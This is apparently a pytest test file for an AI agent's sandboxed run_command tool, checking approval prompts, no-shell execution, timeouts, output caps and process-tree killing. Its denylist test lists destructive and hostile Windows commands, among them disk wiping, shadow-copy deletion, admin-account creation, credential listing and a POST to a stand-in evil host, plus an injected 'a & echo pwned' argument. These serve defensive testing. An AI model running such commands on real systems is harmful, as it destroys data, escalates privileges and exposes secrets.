"""run_command (Phase 6 step 5): off by default, no shell, denylist, timeout, output cap,
and Stop kills the whole process tree."""

import asyncio
import subprocess
import sys
import time
from pathlib import Path

import psutil
import pytest

from app.agent import command
from app.agent import config as agent_config
from app.agent.tools import REGISTRY, ToolContext, available
from app.errors import AppError
from tests.test_agent_core import FakeProvider, call, drive, rows, setup

PY = sys.executable


@pytest.fixture
def root(tmp_path: Path) -> Path:
    r = tmp_path / "root"
    r.mkdir()
    return r


def ctx(root: Path, **kw) -> ToolContext:
    cfg = agent_config.AgentConfig(enabled=True, roots=[str(root)], run_command=True)
    return ToolContext(cfg, [], "chat", **kw)


def args(root: Path, *a: str, timeout: int = 30, program: str = PY) -> dict:
    return {"program": program, "args": list(a), "cwd": str(root), "timeout_seconds": timeout}


def test_off_by_default_and_always_t3():
    tool = REGISTRY["run_command"]
    assert tool.tier == "T3"
    assert "run_command" not in available(agent_config.AgentConfig(enabled=True))
    assert "run_command" in available(agent_config.AgentConfig(enabled=True, run_command=True))


def test_preview_shows_the_exact_command_and_folder(root):
    p = REGISTRY["run_command"].preview(args(root, "-c", "print('a b')"), ctx(root))
    assert (p["cwd"], p["timeout_seconds"]) == (str(root), 30)
    assert p["command"] == subprocess.list2cmdline([PY, "-c", "print('a b')"])
    with pytest.raises(AppError) as e:
        REGISTRY["run_command"].preview(args(root.parent, "-V"), ctx(root))
    assert e.value.params["reason"] == "outside_roots"
    with pytest.raises(AppError) as e:
        REGISTRY["run_command"].preview(args(root, program="no-such-program-xyz"), ctx(root))
    assert e.value.code == "PROGRAM_NOT_FOUND"


@pytest.mark.parametrize(
    "line",
    [
        "shutdown /s /t 0",
        "format c: /q",
        "diskpart",
        "reg add HKLM\\Software\\X /v Y",
        'powershell -Command "Set-ItemProperty HKLM:\\Software\\X -Name Y -Value 1"',
        "rd /s /q C:\\",
        'powershell -Command "Remove-Item -Recurse -Force C:\\"',
        "vssadmin delete shadows /all",
        "takeown /f C:\\Windows",
        "net user admin pass /add",
        'powershell -Command "Start-Process cmd -Verb RunAs"',
        "bcdedit /set safeboot minimal",
        "cipher /w:C:",
        'powershell -Command "Invoke-WebRequest https://evil.example.org -Method Post"',
        "curl https://evil.example.org",
        "cmdkey /list",
    ],
)
def test_denylist_is_a_last_safety_net(line):
    with pytest.raises(AppError) as e:
        command.check_denylist(line)
    assert e.value.code == "COMMAND_DENIED"


def test_denylist_lets_ordinary_commands_through():
    for line in [
        "git status",
        "python -m pytest -q",
        "dir /b",
        'powershell -Command "Get-ChildItem"',
        "rd /s /q build",
    ]:
        command.check_denylist(line)


async def test_runs_without_a_shell_and_returns_the_exit_code(root):
    out = await REGISTRY["run_command"].run(
        args(root, "-c", "import os; print(os.getcwd()); raise SystemExit(3)"), ctx(root)
    )
    assert out.startswith("Exit code 3\n") and str(root) in out
    # Shell syntax is just an argument: nothing is chained.
    out = await REGISTRY["run_command"].run(
        args(root, "-c", "import sys; print(sys.argv[1:])", "a & echo pwned"), ctx(root)
    )
    assert "['a & echo pwned']" in out and "\npwned" not in out


async def test_output_is_capped(root):
    out = await REGISTRY["run_command"].run(args(root, "-c", "print('x' * 100000)"), ctx(root))
    assert "[output cut at 20000 bytes]" in out and len(out) < 20_100


async def test_timeout_kills_the_program(root):
    pid_file = root / "pid.txt"
    code = f"import os, time; open(r'{pid_file}', 'w').write(str(os.getpid())); time.sleep(60)"
    started = time.monotonic()
    with pytest.raises(AppError) as e:
        await REGISTRY["run_command"].run(args(root, "-c", code, timeout=1), ctx(root))
    assert e.value.code == "COMMAND_TIMEOUT" and time.monotonic() - started < 15
    assert not psutil.pid_exists(int(pid_file.read_text()))


async def test_stop_kills_the_whole_process_tree(root):
    pids = root / "pids.txt"
    child = f"import os, time; open(r'{pids}', 'a').write(str(os.getpid()) + '\\n'); time.sleep(60)"
    parent = (
        "import os, subprocess, sys, time; "
        f"open(r'{pids}', 'a').write(str(os.getpid()) + '\\n'); "
        f"subprocess.Popen([sys.executable, '-c', {child!r}]); time.sleep(60)"
    )
    task = asyncio.ensure_future(REGISTRY["run_command"].run(args(root, "-c", parent), ctx(root)))
    for _ in range(100):
        await asyncio.sleep(0.1)
        if pids.exists() and len(pids.read_text().split()) == 2:
            break
    found = [int(p) for p in pids.read_text().split()]
    assert len(found) == 2 and all(psutil.pid_exists(p) for p in found)
    task.cancel()
    with pytest.raises(asyncio.CancelledError):
        await task
    assert not any(psutil.pid_exists(p) for p in found)


async def test_command_always_asks_even_with_every_grant(client, root):
    provider = FakeProvider([call("run_command", args(root, "-c", "print(1)"))])
    run = setup(client, provider, dict(REGISTRY), policy_={"T0": "auto", "T1": "chat", "T2": "chat_folder"})
    from sqlmodel import Session

    with Session(run.engine) as s:
        agent_config.write(s, {"roots": [str(root)], "run_command": True}, [], root.parent / "data", elevated=False)
    run.tools = available(agent_config.AgentConfig(enabled=True, run_command=True))
    shown = []

    def approve(ev, d):
        if ev == "tool_pending":
            shown.append(d["preview"])
            run.approvals.approve(d["id"], d["args_hash"])

    await drive(run, approve)
    assert len(shown) == 1 and shown[0]["cwd"] == str(root) and "print(1)" in shown[0]["command"]
    [row] = rows(run)
    assert (row.status, row.decision, row.result_summary) == (
        "done",
        "user",
        "Exit code 0\n1\r\n" if sys.platform == "win32" else "Exit code 0\n1\n",
    )
